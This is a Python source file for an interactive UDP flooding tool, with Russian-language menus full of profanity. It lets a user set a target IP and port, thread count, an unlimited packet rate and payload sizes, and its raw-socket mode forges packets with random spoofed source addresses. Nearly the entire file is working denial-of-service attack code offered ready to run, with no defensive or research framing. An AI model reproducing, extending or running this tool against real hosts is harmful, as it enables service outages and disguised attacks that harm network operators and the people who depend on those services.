#!/usr/bin/env python3
# udp_flooder_ascii.py - Красивый UDP флудер с интерфейсом

import os
import sys
import socket
import threading
import random
import time
import signal
from typing import Optional
from dataclasses import dataclass
from datetime import datetime

# =============== ASCII ART ===============
MENU_ART = """
╔═══════════════════════════════════════════════════════════════════════════╗
║                                                                           ║
║    █████╗ ██╗  ██╗██╗ ██████╗ ███╗   ███╗    ██╗   ██╗██████╗ ██████╗     ║
║   ██╔══██╗╚██╗██╔╝██║██╔═══██╗████╗ ████║    ██║   ██║██╔══██╗██╔══██╗    ║
║   ███████║ ╚███╔╝ ██║██║   ██║██╔████╔██║    ██║   ██║██║  ██║██████╔╝    ║
║   ██╔══██║ ██╔██╗ ██║██║   ██║██║╚██╔╝██║    ██║   ██║██║  ██║██╔═══╝     ║
║   ██║  ██║██╔╝ ██╗██║╚██████╔╝██║ ╚═╝ ██║    ╚██████╔╝██████╔╝██║         ║
║   ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝ ╚═════╝ ╚═╝     ╚═╝     ╚═════╝ ╚═════╝ ╚═╝         ║
║                                                                           ║
║                    UDP FLOODER v3.0 - AXIOM EDITION                       ║
║                         "хуярим без остановки"                            ║
╚═══════════════════════════════════════════════════════════════════════════╝
"""

BANNER_ATTACK = """
╔═══════════════════════════════════════════════════════════════════════════╗
║                         🔥 АТАКА АКТИВИРОВАНА 🔥                          ║
╚═══════════════════════════════════════════════════════════════════════════╝
"""

BANNER_STOP = """
╔═══════════════════════════════════════════════════════════════════════════╗
║                         ⚠️  АТАКА ОСТАНОВЛЕНА ⚠️                           ║
╚═══════════════════════════════════════════════════════════════════════════╝
"""

STATS_BAR = """
┌───────────────────────────────────────────────────────────────────────────┐
│ 📊 СТАТИСТИКА                                                             │
├───────────────────────────────────────────────────────────────────────────┤
"""

@dataclass
class AttackConfig:
    target_ip: str = ""
    target_port: int = 0
    duration: int = 30
    threads: int = 8
    packets_per_second: int = 10000
    mode: str = "normal"
    spoof_ips: bool = False
    min_payload: int = 64
    max_payload: int = 4096

class UDPFlooderASCII:
    def __init__(self):
        self.config = AttackConfig()
        self.running = False
        self.total_packets = 0
        self.lock = threading.Lock()
        self.attack_thread = None
        self.stats_thread = None
        self.start_time = 0
        
        signal.signal(signal.SIGINT, self._signal_handler)
    
    def _signal_handler(self, sig, frame):
        if self.running:
            print("\n[!] Ctrl+C detected, останавливаю атаку...")
            self.stop_attack()
        else:
            print("\n[!] Выход...")
            sys.exit(0)
    
    def clear_screen(self):
        os.system('clear' if os.name == 'posix' else 'cls')
    
    def print_menu(self):
        self.clear_screen()
        print(MENU_ART)
        print("\n" + "="*80)
        print("                      ГЛАВНОЕ МЕНЮ")
        print("="*80)
        
        current_status = "[АКТИВНО]" if self.running else "[ГОТОВ]"
        print(f"\n 📌 СТАТУС: {current_status}")
        
        print(f"\n 🎯 ТЕКУЩАЯ ЦЕЛЬ:")
        if self.config.target_ip:
            print(f"    IP:   {self.config.target_ip}")
            print(f"    PORT: {self.config.target_port}")
        else:
            print("    НЕ ЗАДАНО")
        
        print(f"\n ⚙️  НАСТРОЙКИ:")
        print(f"    Длительность (сек):  {self.config.duration}")
        print(f"    Потоков:              {self.config.threads}")
        print(f"    Пакетов/сек (поток):  {self.config.packets_per_second if self.config.packets_per_second > 0 else 'БЕЗ ЛИМИТА'}")
        print(f"    Режим:                {self.config.mode.upper()}")
        print(f"    Подмена IP:           {'ДА' if self.config.spoof_ips else 'НЕТ'}")
        print(f"    Payload:              {self.config.min_payload}-{self.config.max_payload} байт")
        
        print("\n" + "="*80)
        print(" 📋 ДОСТУПНЫЕ ДЕЙСТВИЯ:")
        print("="*80)
        print("""
  [1]  🎯  Задать IP и порт цели
  [2]  ⚙️   Настроить параметры атаки
  [3]  🚀  ЗАПУСТИТЬ АТАКУ
  [4]  🛑  ОСТАНОВИТЬ АТАКУ
  [5]  📊  Показать статистику
  [6]  💾  Сохранить конфиг
  [7]  📂  Загрузить конфиг
  [8]  🧹  Сбросить настройки
  [9]  ❌  Выход
""")
        print("="*80)
    
    def input_ip_port(self):
        """Ввод IP и порта с валидацией"""
        self.clear_screen()
        print(MENU_ART)
        print("\n" + "="*80)
        print("                    🎯 ЗАДАНИЕ ЦЕЛИ")
        print("="*80)
        print("\n[!] Введи данные цели (нахуй эти аргументы командной строки)")
        print("-"*80)
        
        while True:
            ip = input("\n 🌐 IP адрес цели: ").strip()
            if ip.lower() == 'exit':
                return
            if not ip:
                print(" [!] IP не может быть пустым, бля!")
                continue
            
            # Простая валидация IP
            parts = ip.split('.')
            if len(parts) == 4:
                try:
                    valid = all(0 <= int(p) <= 255 for p in parts)
                    if valid:
                        break
                except:
                    pass
            print(" [!] Некорректный IP формат! Пример: 192.168.1.100")
        
        while True:
            try:
                port_input = input(" 🔌 Порт цели: ").strip()
                if port_input.lower() == 'exit':
                    return
                port = int(port_input)
                if 1 <= port <= 65535:
                    break
                print(" [!] Порт должен быть от 1 до 65535!")
            except ValueError:
                print(" [!] Введи число, дебил!")
        
        self.config.target_ip = ip
        self.config.target_port = port
        
        print(f"\n ✅ Цель установлена: {ip}:{port}")
        print("\n Нажми Enter для возврата в меню...")
        input()
    
    def configure_attack(self):
        """Расширенные настройки атаки"""
        self.clear_screen()
        print(MENU_ART)
        print("\n" + "="*80)
        print("                    ⚙️  НАСТРОЙКА АТАКИ")
        print("="*80)
        
        print(f"\n 📍 ТЕКУЩИЕ НАСТРОЙКИ:")
        print(f"    1. Длительность (сек):     {self.config.duration}")
        print(f"    2. Количество потоков:     {self.config.threads}")
        print(f"    3. Пакетов/сек на поток:   {self.config.packets_per_second if self.config.packets_per_second > 0 else 'БЕЗ ЛИМИТА'}")
        print(f"    4. Режим (raw/normal):     {self.config.mode}")
        print(f"    5. Подмена IP (spoof):     {'ДА' if self.config.spoof_ips else 'НЕТ'}")
        print(f"    6. Размер payload (мин):   {self.config.min_payload}")
        print(f"    7. Размер payload (макс):  {self.config.max_payload}")
        
        print("\n" + "-"*80)
        choice = input("\n Выбери параметр для изменения (1-7, Enter - назад): ").strip()
        
        if choice == '1':
            try:
                val = int(input(" Длительность в секундах: "))
                if val > 0:
                    self.config.duration = val
                    print(f" ✅ Установлено: {val} сек")
                else:
                    print(" [!] Должно быть больше 0!")
            except:
                print(" [!] Введи число!")
        
        elif choice == '2':
            try:
                val = int(input(" Количество потоков (1-100): "))
                if 1 <= val <= 100:
                    self.config.threads = val
                    print(f" ✅ Установлено: {val} потоков")
                else:
                    print(" [!] От 1 до 100!")
            except:
                print(" [!] Введи число!")
        
        elif choice == '3':
            try:
                val = input(" Пакетов/сек на поток (0 = без лимита): ")
                val = int(val)
                if val >= 0:
                    self.config.packets_per_second = val
                    print(f" ✅ Установлено: {val if val > 0 else 'БЕЗ ЛИМИТА'}")
                else:
                    print(" [!] Не может быть отрицательным!")
            except:
                print(" [!] Введи число!")
        
        elif choice == '4':
            mode = input(" Режим (raw - подмена IP требует root / normal - обычный): ").strip().lower()
            if mode in ['raw', 'normal']:
                self.config.mode = mode
                if mode == 'raw':
                    self.config.spoof_ips = True
                print(f" ✅ Режим: {mode.upper()}")
            else:
                print(" [!] Только 'raw' или 'normal'!")
        
        elif choice == '5':
            spoof = input(" Подменять IP? (y/n): ").strip().lower()
            if spoof == 'y':
                self.config.spoof_ips = True
                if self.config.mode != 'raw':
                    print(" ⚠️  Подмена IP работает только в raw режиме! Переключаю режим на raw.")
                    self.config.mode = 'raw'
                print(" ✅ Подмена IP включена")
            else:
                self.config.spoof_ips = False
                print(" ✅ Подмена IP выключена")
        
        elif choice == '6':
            try:
                val = int(input(" Минимальный размер payload (байт): "))
                if 1 <= val <= self.config.max_payload:
                    self.config.min_payload = val
                    print(f" ✅ Установлено: {val} байт")
                else:
                    print(f" [!] От 1 до {self.config.max_payload}!")
            except:
                print(" [!] Введи число!")
        
        elif choice == '7':
            try:
                val = int(input(" Максимальный размер payload (байт): "))
                if val >= self.config.min_payload and val <= 65507:
                    self.config.max_payload = val
                    print(f" ✅ Установлено: {val} байт")
                else:
                    print(f" [!] От {self.config.min_payload} до 65507!")
            except:
                print(" [!] Введи число!")
        
        else:
            return
        
        print("\n Нажми Enter для продолжения...")
        input()
    
    def generate_payload(self) -> bytes:
        size = random.randint(self.config.min_payload, self.config.max_payload)
        return os.urandom(size)
    
    def random_ip(self) -> str:
        return f"{random.randint(1,254)}.{random.randint(0,254)}.{random.randint(0,254)}.{random.randint(1,254)}"
    
    def create_raw_packet(self, src_ip: str, dst_ip: str, dst_port: int, payload: bytes) -> bytes:
        import struct
        
        ip_version = 4
        ip_ihl = 5
        ip_tos = 0
        ip_tot_len = 20 + 8 + len(payload)
        ip_id = random.randint(0, 65535)
        ip_frag_off = 0
        ip_ttl = 64
        ip_proto = socket.IPPROTO_UDP
        ip_check = 0
        ip_saddr = socket.inet_aton(src_ip)
        ip_daddr = socket.inet_aton(dst_ip)
        
        ip_header = struct.pack('!BBHHHBBH4s4s',
            (ip_version << 4) + ip_ihl, ip_tos, ip_tot_len,
            ip_id, ip_frag_off, ip_ttl, ip_proto, ip_check,
            ip_saddr, ip_daddr)
        
        udp_sport = random.randint(1024, 65535)
        udp_dport = dst_port
        udp_len = 8 + len(payload)
        udp_check = 0
        
        udp_header = struct.pack('!HHHH', udp_sport, udp_dport, udp_len, udp_check)
        
        return ip_header + udp_header + payload
    
    def raw_worker(self, worker_id: int):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except PermissionError:
            print(f"\n[!] Воркер {worker_id}: НАХУЙ, НУЖЕН ROOT ДЛЯ RAW РЕЖИМА!")
            return
        except Exception as e:
            return
        
        dest_addr = (self.config.target_ip, 0)
        interval = 1.0 / self.config.packets_per_second if self.config.packets_per_second > 0 else 0
        
        while self.running:
            start = time.perf_counter()
            src_ip = self.random_ip() if self.config.spoof_ips else "0.0.0.0"
            payload = self.generate_payload()
            packet = self.create_raw_packet(src_ip, self.config.target_ip, self.config.target_port, payload)
            
            try:
                sock.sendto(packet, dest_addr)
                with self.lock:
                    self.total_packets += 1
            except:
                pass
            
            if interval > 0:
                elapsed = time.perf_counter() - start
                if elapsed < interval:
                    time.sleep(interval - elapsed)
        
        sock.close()
    
    def normal_worker(self, worker_id: int):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 2*1024*1024)
        except:
            return
        
        dest_addr = (self.config.target_ip, self.config.target_port)
        interval = 1.0 / self.config.packets_per_second if self.config.packets_per_second > 0 else 0
        
        while self.running:
            start = time.perf_counter()
            payload = self.generate_payload()
            
            try:
                sock.sendto(payload, dest_addr)
                with self.lock:
                    self.total_packets += 1
            except:
                pass
            
            if interval > 0:
                elapsed = time.perf_counter() - start
                if elapsed < interval:
                    time.sleep(interval - elapsed)
        
        sock.close()
    
    def stats_printer(self):
        last_count = 0
        while self.running:
            time.sleep(1)
            if not self.running:
                break
            
            elapsed = time.time() - self.start_time
            current = self.total_packets
            pps = current - last_count
            avg = current / elapsed if elapsed > 0 else 0
            
            self.clear_screen()
            print(MENU_ART)
            print(STATS_BAR)
            print(f"│                                                                           │")
            print(f"│  🎯 Цель:        {self.config.target_ip}:{self.config.target_port}")
            print(f"│  ⏱️  Время:       {elapsed:.0f} / {self.config.duration} сек")
            print(f"│  📦 Пакетов:     {current:,}")
            print(f"│  ⚡ PPS:         {pps:,}")
            print(f"│  📊 Средний PPS: {avg:.0f}")
            print(f"│  🔧 Потоков:     {self.config.threads}")
            print(f"│  🚀 Режим:       {self.config.mode.upper()}")
            print(f"│                                                                           │")
            print("└───────────────────────────────────────────────────────────────────────────┘")
            print("\n [Нажми Ctrl+C для остановки атаки]")
            
            last_count = current
    
    def start_attack(self):
        if not self.config.target_ip or self.config.target_port == 0:
            print("\n[!] Сначала задай цель, босс! (пункт 1 в меню)")
            print("\nНажми Enter...")
            input()
            return
        
        if self.running:
            print("\n[!] Атака уже хуярит!")
            print("\nНажми Enter...")
            input()
            return
        
        if self.config.mode == "raw":
            if os.geteuid() != 0:
                print("\n[!] RAW РЕЖИМ ТРЕБУЕТ ROOT! Запусти с sudo или переключи в normal режим")
                print("\nНажми Enter...")
                input()
                return
        
        self.clear_screen()
        print(MENU_ART)
        print(BANNER_ATTACK)
        print(f"\n   🎯 Цель: {self.config.target_ip}:{self.config.target_port}")
        print(f"   ⏱️  Длительность: {self.config.duration} секунд")
        print(f"   🔧 Потоков: {self.config.threads}")
        print(f"   🚀 Режим: {self.config.mode.upper()}")
        print(f"\n   [!] АТАКА ЗАПУЩЕНА! Через {self.config.duration} сек остановится")
        print("   [!] Или нажми Ctrl+C для ранней остановки")
        print("\n" + "="*80)
        
        self.running = True
        self.total_packets = 0
        self.start_time = time.time()
        
        workers = []
        worker_func = self.raw_worker if self.config.mode == "raw" else self.normal_worker
        
        for i in range(self.config.threads):
            t = threading.Thread(target=worker_func, args=(i,))
            t.daemon = True
            t.start()
            workers.append(t)
        
        self.stats_thread = threading.Thread(target=self.stats_printer, daemon=True)
        self.stats_thread.start()
        
        time.sleep(self.config.duration)
        
        if self.running:
            self.stop_attack()
        
        print(BANNER_STOP)
        print(f"\n   📊 ИТОГО: {self.total_packets:,} пакетов за {self.config.duration} сек")
        print(f"   📈 Средний PPS: {self.total_packets / self.config.duration:.0f}")
        print("\nНажми Enter для возврата в меню...")
        input()
    
    def stop_attack(self):
        if not self.running:
            return
        self.running = False
        time.sleep(0.5)
    
    def show_stats(self):
        if not self.config.target_ip:
            print("\n[!] Нет данных, атака не запускалась")
        else:
            print(f"\n 📊 ПОСЛЕДНЯЯ АТАКА:")
            print(f"    Цель: {self.config.target_ip}:{self.config.target_port}")
            print(f"    Пакетов отправлено: {self.total_packets:,}")
        
        print("\nНажми Enter...")
        input()
    
    def save_config(self):
        import json
        config_data = {
            'target_ip': self.config.target_ip,
            'target_port': self.config.target_port,
            'duration': self.config.duration,
            'threads': self.config.threads,
            'packets_per_second': self.config.packets_per_second,
            'mode': self.config.mode,
            'spoof_ips': self.config.spoof_ips,
            'min_payload': self.config.min_payload,
            'max_payload': self.config.max_payload
        }
        
        filename = f"config_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w') as f:
            json.dump(config_data, f, indent=4)
        
        print(f"\n ✅ Конфиг сохранён в {filename}")
        print("\nНажми Enter...")
        input()
    
    def load_config(self):
        import json
        import glob
        
        files = glob.glob("config_*.json")
        if not files:
            print("\n[!] Нет сохранённых конфигов!")
            print("\nНажми Enter...")
            input()
            return
        
        print("\n 📂 ДОСТУПНЫЕ КОНФИГИ:")
        for i, f in enumerate(files[:10]):
            print(f"    {i+1}. {f}")
        
        try:
            choice = int(input("\n Выбери номер (0 - отмена): "))
            if choice == 0:
                return
            filename = files[choice-1]
            with open(filename, 'r') as f:
                data = json.load(f)
            
            self.config.target_ip = data.get('target_ip', '')
            self.config.target_port = data.get('target_port', 0)
            self.config.duration = data.get('duration', 30)
            self.config.threads = data.get('threads', 8)
            self.config.packets_per_second = data.get('packets_per_second', 10000)
            self.config.mode = data.get('mode', 'normal')
            self.config.spoof_ips = data.get('spoof_ips', False)
            self.config.min_payload = data.get('min_payload', 64)
            self.config.max_payload = data.get('max_payload', 4096)
            
            print(f"\n ✅ Конфиг загружен из {filename}")
        except:
            print("\n[!] Ошибка загрузки!")
        
        print("\nНажми Enter...")
        input()
    
    def reset_config(self):
        self.config = AttackConfig()
        print("\n 🧹 Настройки сброшены к значениям по умолчанию!")
        print("\nНажми Enter...")
        input()
    
    def run(self):
        while True:
            self.print_menu()
            choice = input("\n Выбери действие (1-9): ").strip()
            
            if choice == '1':
                self.input_ip_port()
            elif choice == '2':
                self.configure_attack()
            elif choice == '3':
                self.start_attack()
            elif choice == '4':
                self.stop_attack()
            elif choice == '5':
                self.show_stats()
            elif choice == '6':
                self.save_config()
            elif choice == '7':
                self.load_config()
            elif choice == '8':
                self.reset_config()
            elif choice == '9':
                if self.running:
                    self.stop_attack()
                print("\n ❌ Выход. Удачи, босс!")
                sys.exit(0)
            else:
                print("\n [!] Неверный выбор, бля! 1-9")
                time.sleep(1)

if __name__ == "__main__":
    app = UDPFlooderASCII()
    app.run()
